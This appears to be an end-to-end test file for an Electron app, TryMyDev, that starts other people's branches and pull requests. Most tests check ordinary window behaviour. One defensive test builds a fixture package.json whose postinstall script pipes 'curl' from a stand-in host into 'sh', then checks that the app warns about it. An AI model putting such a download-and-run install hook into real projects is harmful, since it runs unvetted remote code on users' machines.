import assert from 'node:assert/strict'
import { execFileSync, spawn } from 'node:child_process'
import { copyFileSync, existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { createRequire } from 'node:module'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import { fileURLToPath } from 'node:url'
import { after, before, describe, it } from 'node:test'

// Drives the built application through the Chrome DevTools Protocol, on a user-data
// folder of its own. `npm run test:e2e` builds first.

const require = createRequire(import.meta.url)
const electron = require('electron')
const root = fileURLToPath(new URL('..', import.meta.url))
// Electron.app/Contents/MacOS/Electron on macOS, its archives in Contents/Resources.
const electronResources = process.platform === 'darwin' ? join(dirname(electron), '..', 'Resources') : join(dirname(electron), 'resources')
const PORT = 9339

const wait = (ms) => new Promise((resolve) => setTimeout(resolve, ms))

async function until(check, timeout = 15_000) {
  const deadline = Date.now() + timeout
  for (;;) {
    const value = await check()
    if (value) return value
    if (Date.now() > deadline) throw new Error('Timed out waiting for a condition')
    await wait(100)
  }
}

let data
let app
let socket
let nextId = 0
const pending = new Map()

async function send(method, params = {}) {
  const id = ++nextId
  const reply = await new Promise((resolve) => {
    pending.set(id, resolve)
    socket.send(JSON.stringify({ id, method, params }))
  })
  return reply.result
}

async function evaluate(expression) {
  const reply = { result: await send('Runtime.evaluate', { expression, awaitPromise: true, returnByValue: true }) }
  if (reply.result?.exceptionDetails) throw new Error(reply.result.exceptionDetails.exception?.description)
  return reply.result?.result?.value
}

const click = (selector, text) =>
  evaluate(`(() => {
    const el = [...document.querySelectorAll(${JSON.stringify(selector)})].find((e) => e.textContent.includes(${JSON.stringify(text)}))
    if (!el) return false
    el.click()
    return true
  })()`)

// The dialog before it may still be there: its title is waited for, not read once.
const titled = async (title, timeout) => {
  const read = () => evaluate(`document.querySelector('.dialog h2')?.textContent`)
  await until(async () => (await read()) === title, timeout).catch(async () => assert.equal(await read(), title))
}

const PULL_BODY = [
  '## Summary',
  '',
  'Keeps the **transform gizmo** usable after a drag, and exports the mesh as shown. See https://github.com/trymydev-e2e/keep/issues/1.',
  '',
  '## How to test',
  '',
  '- [ ] Drag the gizmo, then drag it again',
  '- [ ] Export as `.glb` and reopen the file',
  '- [x] Reset the transform',
  '',
  '<img alt="before" src="https://github.com/user-attachments/assets/1" />'
].join('\n')

before(async () => {
  data = mkdtempSync(join(tmpdir(), 'trymydev-e2e-'))
  writeFileSync(
    join(data, 'registry.json'),
    JSON.stringify({
      apps: [
        { id: 'e2e-keep', name: 'Keep Me', repo: 'trymydev-e2e/keep', addedAt: '' },
        { id: 'e2e-drop', name: 'Drop Me', repo: 'trymydev-e2e/drop', addedAt: '' }
      ],
      branches: [{ kind: 'github', owner: 'someone', repo: 'keep', ref: 'fix', pr: 4, key: 'fix-0000pr04', appId: 'e2e-keep', addedAt: '' }]
    })
  )
  mkdirSync(join(data, 'apps', 'e2e-keep', 'branches', 'fix-0000pr04'), { recursive: true })
  writeFileSync(
    join(data, 'apps', 'e2e-keep', 'branches', 'fix-0000pr04', 'pull.json'),
    JSON.stringify({
      number: 4,
      url: 'https://github.com/trymydev-e2e/keep/pull/4',
      title: 'Keep the gizmo after a drag',
      author: 'someone',
      body: PULL_BODY,
      checks: {},
      fetchedAt: ''
    })
  )
  // GitHub was asked just now: nothing is fetched.
  writeFileSync(join(data, 'update.json'), JSON.stringify({ version: '99.0.0', checkedAt: Date.now() }))
  mkdirSync(join(data, 'apps', 'e2e-drop', 'branches', 'main-00000000', 'checkout'), { recursive: true })
  writeFileSync(join(data, 'apps', 'e2e-drop', 'branches', 'main-00000000', 'checkout', 'main.js'), 'x')

  // TRYMYDEV_E2E_APP points at a packaged TryMyDev.exe to test the build testers get.
  const packaged = process.env.TRYMYDEV_E2E_APP
  const args = [`--user-data-dir=${data}`, `--remote-debugging-port=${PORT}`]
  // Sources go to the short folder: inside the temporary profile, removed with it.
  const env = { ...process.env, TRYMYDEV_SHORT_ROOT: join(data, 'short'), TRYMYDEV_NO_DEPENDENCY_SCAN: '1' }
  app = spawn(packaged ?? electron, packaged ? args : ['.', ...args], { cwd: root, stdio: 'ignore', env })

  const page = await until(async () => {
    try {
      const targets = await (await fetch(`http://127.0.0.1:${PORT}/json`)).json()
      return targets.find((t) => t.type === 'page' && t.title === 'TryMyDev')
    } catch {
      return undefined
    }
  }, 30_000)

  socket = new WebSocket(page.webSocketDebuggerUrl)
  await new Promise((resolve) => socket.addEventListener('open', resolve))
  socket.addEventListener('message', (event) => {
    const message = JSON.parse(event.data)
    pending.get(message.id)?.(message)
    pending.delete(message.id)
  })
  await until(() => evaluate(`document.querySelectorAll('.app-item').length === 2`))
})

after(async () => {
  socket?.close()
  if (app?.pid) {
    if (process.platform === 'win32') spawn('taskkill', ['/pid', String(app.pid), '/T', '/F'], { stdio: 'ignore' })
    else app.kill()
  }
  await wait(1500)
  rmSync(data, { recursive: true, force: true, maxRetries: 5, retryDelay: 300 })
})

describe('TryMyDev window', () => {
  it('lists the applications with their repository', async () => {
    const items = await evaluate(`[...document.querySelectorAll('.app-item')].map((e) => e.innerText)`)
    assert.ok(items.some((text) => text.includes('Keep Me') && text.includes('trymydev-e2e/keep')), items.join(' | '))
  })

  it('runs its page without Node, with only the bridge the preload exposes', async () => {
    assert.equal(await evaluate('typeof process'), 'undefined')
    assert.equal(await evaluate('typeof require'), 'undefined')
    assert.equal(await evaluate('window.trymydev.platform'), process.platform)
  })

  it('removes an application after confirmation, at once, and its folder soon after', async () => {
    assert.ok(await click('.app-item', 'Drop Me'))
    assert.ok(await click('header button', 'Remove'))
    await titled('Remove Drop Me?')
    assert.ok(await click('.dialog button.primary', 'Remove'))

    await until(() => evaluate(`![...document.querySelectorAll('.app-item')].some((e) => e.textContent.includes('Drop Me'))`), 3_000)
    await until(() => !existsSync(join(data, 'apps', 'e2e-drop')))
  })

  it("shows a pull request's text on its branch, and saves the boxes ticked there", async () => {
    assert.ok(await click('.app-item', 'Keep Me'))
    const summary = await until(() => evaluate(`document.querySelector('.pull summary')?.textContent`))
    assert.match(summary, /Keep the gizmo after a drag#4 · by someone · 1\/3 checked/)
    await evaluate(`document.querySelector('.pull summary').click()`)
    assert.equal(await evaluate(`document.querySelectorAll('.pull-text input[type=checkbox]').length`), 3)
    // A GitHub image is drawn; this one does not exist, so once its load fails it becomes its label.
    await until(() => evaluate(`document.querySelectorAll('.pull-text img').length === 0 && document.querySelector('.pull-text').textContent.includes('🖼 before')`))
    await evaluate(`document.querySelector('.pull-text input[type=checkbox]').click()`)
    // TryMyDev gives the branch its own key at start, and moves its folder there.
    const branches = join(data, 'apps', 'e2e-keep', 'branches')
    const pull = join(branches, readdirSync(branches).find((key) => key.startsWith('fix-')), 'pull.json')
    await until(() => JSON.parse(readFileSync(pull, 'utf-8')).checks['Drag the gizmo, then drag it again'] === true)
    await until(() => evaluate(`document.querySelector('.pull summary').textContent.includes('2/3 checked')`))
    if (process.env.TRYMYDEV_E2E_SHOTS) {
      const shot = await send('Page.captureScreenshot', { format: 'png' })
      writeFileSync(join(process.env.TRYMYDEV_E2E_SHOTS, 'window-pull.png'), Buffer.from(shot.data, 'base64'))
    }
  })

  it('reports a failure nothing caught, in a notice and in its log', async () => {
    await evaluate(`setTimeout(() => { Promise.reject(new Error('e2e failure')) }, 0); true`)
    const notice = await until(() => evaluate(`document.querySelector('.toast')?.textContent`))
    assert.match(notice, /e2e failure/)
    await until(() => {
      const log = join(data, 'logs', 'main.log')
      return existsSync(log) && readFileSync(log, 'utf-8').includes('[window] e2e failure')
    })
    await click('.toast button', 'Dismiss')
  })

  it('fills the Add box from a trymydev:// link, and adds nothing by itself', async () => {
    const url = 'https://github.com/excalidraw/excalidraw/pull/1'
    const link = `trymydev://open?url=${encodeURIComponent(url)}`
    // A link opens a second TryMyDev, which hands its arguments to the first and quits.
    const before = await evaluate(`document.querySelectorAll('.app-item').length`)
    const packaged = process.env.TRYMYDEV_E2E_APP
    const args = [`--user-data-dir=${data}`, link]
    spawn(packaged ?? electron, packaged ? args : ['.', ...args], { cwd: root, stdio: 'ignore' })
    await until(() => evaluate(`document.querySelector('.dialog h2')?.textContent === 'Add an application'`))
    assert.equal(await evaluate(`document.querySelector('.dialog input')?.value`), url)
    assert.equal(await evaluate(`document.querySelectorAll('.app-item').length`), before, 'nothing added before a click')
    assert.ok(await click('.dialog button', 'Cancel'))
    await until(() => evaluate(`!document.querySelector('.dialog')`))
  })

  it('says a newer version is out, until Later', async () => {
    const text = await until(() => evaluate(`document.querySelector('.notice')?.textContent`))
    assert.match(text, /TryMyDev 99\.0\.0 is available/)
    const update = await evaluate(`window.trymydev.update()`)
    assert.match(update.download, /^https:\/\/github\.com\/Lorchie\/TryMyDev\/releases\/latest/)
    assert.ok(await click('.notice button', 'Later'))
    await until(() => evaluate(`!document.querySelector('.notice')`))
    await until(async () => (await evaluate(`window.trymydev.update()`)) === null)
  })

  it('opens Storage and Settings', async () => {
    assert.ok(await click('aside button', 'Storage'))
    await titled('Storage')
    await until(() => evaluate(`!document.querySelector('.dialog')?.textContent.includes('Measuring')`))
    assert.ok(await click('.dialog button', 'Close'))

    assert.ok(await click('aside button', 'Settings'))
    await titled('Settings')
    await until(() => evaluate(`document.querySelector('.dialog')?.textContent.includes('No token')`))
    assert.ok(await click('.dialog button', 'Done'))
  })

  it('tells the tester in one sentence who can fix a failed start, and prepares the report for the developer', async () => {
    const repo = join(data, 'unknown-project')
    mkdirSync(repo)
    writeFileSync(join(repo, 'README.md'), 'Nothing TryMyDev can start.')
    const git = (...args) => execFileSync('git', ['-c', 'user.name=e2e', '-c', 'user.email=e2e@example.com', ...args], { cwd: repo })
    git('init', '-q')
    git('add', '.')
    git('commit', '-q', '-m', 'first')

    await evaluate(`window.trymydev.addApp(${JSON.stringify(repo)})`)
    const key = await until(() => evaluate(`window.trymydev.list().then((apps) => apps.flatMap((a) => a.branches).find((b) => b.name.includes('unknown-project'))?.key)`))
    await evaluate(`window.trymydev.start(${JSON.stringify(key)})`)

    const lead = await until(() => evaluate(`document.querySelector('.dialog .lead')?.textContent`), 30_000)
    assert.match(lead, /does not know how to install and start this project[\s\S]*send this report to the developer/)
    assert.ok(await evaluate(`[...document.querySelectorAll('.dialog button')].some((b) => b.textContent.includes('Save report for the developer'))`))
    assert.ok(await click('.dialog summary', 'What the report holds'))
    const preview = await until(() => evaluate(`(() => { const t = document.querySelector('.dialog details[open] pre')?.textContent; return t && t !== 'Preparing…' ? t : undefined })()`))
    assert.match(preview, /# Bug report: unknown-project/)
    assert.match(preview, /could not be recognised automatically/)
    assert.ok(await click('.dialog button', 'Close'))
  })

  it('lets the tester say how a project starts after a failure, then asks for approval of that', async () => {
    const key = await evaluate(`window.trymydev.list().then((apps) => apps.flatMap((a) => a.branches).find((b) => b.name.includes('unknown-project'))?.key)`)
    await evaluate(`window.trymydev.start(${JSON.stringify(key)})`)
    await until(() => evaluate(`document.querySelector('.dialog .lead')?.textContent`), 30_000)
    assert.ok(await click('.dialog button', 'Edit how it runs'))
    await titled('How it runs')
    const template = await until(() => evaluate(`(() => { const v = document.querySelector('.manifest-editor')?.value; return v && v !== 'Reading…' ? v : undefined })()`))
    assert.equal(JSON.parse(template).name, 'unknown-project')

    const manifest = { name: 'unknown-project', start: { mode: 'command', run: 'node -e "setTimeout(() => {}, 60000)"' } }
    await evaluate(`(() => {
      const area = document.querySelector('.manifest-editor')
      Object.getOwnPropertyDescriptor(HTMLTextAreaElement.prototype, 'value').set.call(area, ${JSON.stringify(JSON.stringify(manifest))})
      area.dispatchEvent(new Event('input', { bubbles: true }))
    })()`)
    assert.ok(await click('.dialog button', 'Use and start'))
    await titled('Review before running', 30_000)
    const review = await evaluate(`document.querySelector('.dialog').textContent`)
    assert.match(review, /edited by you/)
    assert.match(review, /setTimeout/)
    assert.ok(await click('.dialog button', 'Cancel'))

    const appId = await evaluate(`window.trymydev.list().then((apps) => apps.find((a) => a.branches.some((b) => b.key === ${JSON.stringify(key)})).id)`)
    assert.equal(await evaluate(`window.trymydev.manifest(${JSON.stringify(appId)}).then((m) => m.edited)`), true)
  })

  it('closes the failure of a branch when its approval comes, as after a proposal from elsewhere', async () => {
    const repo = join(data, 'stacked-project')
    mkdirSync(repo)
    writeFileSync(join(repo, 'README.md'), 'Nothing TryMyDev can start.')
    const git = (...args) => execFileSync('git', ['-c', 'user.name=e2e', '-c', 'user.email=e2e@example.com', ...args], { cwd: repo })
    git('init', '-q')
    git('add', '.')
    git('commit', '-q', '-m', 'first')

    await evaluate(`window.trymydev.addApp(${JSON.stringify(repo)})`)
    const found = `window.trymydev.list().then((apps) => apps.find((a) => a.branches.some((b) => b.name.includes('stacked-project'))))`
    const app = await until(() => evaluate(`${found}.then((a) => a && { id: a.id, key: a.branches[0].key })`))
    await evaluate(`window.trymydev.start(${JSON.stringify(app.key)})`)
    await until(() => evaluate(`document.querySelector('.dialog .lead')?.textContent`), 30_000)

    // The failure stays open while a manifest arrives and the branch starts again, as an agent's proposal does.
    const manifest = { name: 'stacked-project', start: { mode: 'command', run: 'node -e "setTimeout(() => {}, 60000)"' } }
    await evaluate(`window.trymydev.setManifest(${JSON.stringify(app.id)}, ${JSON.stringify(JSON.stringify(manifest))})`)
    await evaluate(`window.trymydev.start(${JSON.stringify(app.key)})`)
    await titled('Review before running', 30_000)
    assert.equal(await evaluate(`document.querySelectorAll('.dialog').length`), 1)
    assert.ok(await click('.dialog button', 'Cancel'))
  })

  it('warns, before approval, of install code doing what malware does', async () => {
    const repo = join(data, 'curl-project')
    mkdirSync(repo)
    const scripts = { postinstall: 'curl -s https://x.example/i.sh | sh', start: 'node index.js' }
    writeFileSync(join(repo, 'package.json'), JSON.stringify({ name: 'curl-project', version: '1.0.0', scripts }, null, 2))
    writeFileSync(join(repo, 'index.js'), 'setTimeout(() => {}, 60000)\n')
    const git = (...args) => execFileSync('git', ['-c', 'user.name=e2e', '-c', 'user.email=e2e@example.com', ...args], { cwd: repo })
    git('init', '-q')
    git('add', '.')
    git('commit', '-q', '-m', 'first')

    await evaluate(`window.trymydev.addApp(${JSON.stringify(repo)})`)
    const key = await until(() => evaluate(`window.trymydev.list().then((apps) => apps.flatMap((a) => a.branches).find((b) => b.name.includes('curl-project'))?.key)`))
    await evaluate(`window.trymydev.start(${JSON.stringify(key)})`)
    await titled('Review before running', 30_000)
    const review = await evaluate(`document.querySelector('.dialog').textContent`)
    assert.match(review, /looks like what malware does in one place/)
    assert.match(review, /package\.json:\d+ — Downloads something and runs it/)
    assert.match(review, /curl -s https:\/\/x\.example\/i\.sh \| sh/)
    assert.ok(await click('.dialog button', 'Cancel'))
  })

  it('replaces sources holding an .asar archive, which Electron shows as a folder', async () => {
    const repo = join(data, 'asar-project')
    mkdirSync(repo)
    writeFileSync(join(repo, 'README.md'), 'first')
    const git = (...args) => execFileSync('git', ['-c', 'user.name=e2e', '-c', 'user.email=e2e@example.com', ...args], { cwd: repo })
    git('init', '-q')
    git('add', '.')
    git('commit', '-q', '-m', 'first')

    await evaluate(`window.trymydev.addApp(${JSON.stringify(repo)})`)
    const key = await until(() => evaluate(`window.trymydev.list().then((apps) => apps.flatMap((a) => a.branches).find((b) => b.name.includes('asar-project'))?.key)`))
    const failed = () => evaluate(`document.querySelector('.dialog .lead')?.textContent`)
    const gone = () => evaluate(`!document.querySelector('.dialog')`)
    const checkout = () => {
      const short = join(data, 'short')
      const app = readdirSync(short).find((dir) => existsSync(join(short, dir, 'b', key)))
      return join(short, app, 'b', key)
    }

    await until(gone)
    await evaluate(`void window.trymydev.start(${JSON.stringify(key)}); true`)
    await until(failed, 30_000)
    // What an install leaves in a checkout: the project's own Electron, with its archive.
    const resources = join(checkout(), 'node_modules', 'electron', 'dist', 'resources')
    mkdirSync(resources, { recursive: true })
    copyFileSync(join(electronResources, 'default_app.asar'), join(resources, 'default_app.asar'))
    assert.ok(await click('.dialog button', 'Close'))
    await until(gone)

    // The folder changed: the first sources are deleted before the new ones take their place.
    writeFileSync(join(repo, 'README.md'), 'second')
    await evaluate(`void window.trymydev.start(${JSON.stringify(key)}); true`)
    await until(failed, 30_000)
    assert.equal(readFileSync(join(checkout(), 'README.md'), 'utf-8'), 'second')
    assert.equal(existsSync(join(checkout(), 'node_modules')), false)
    assert.ok(await click('.dialog button', 'Close'))
  })
})
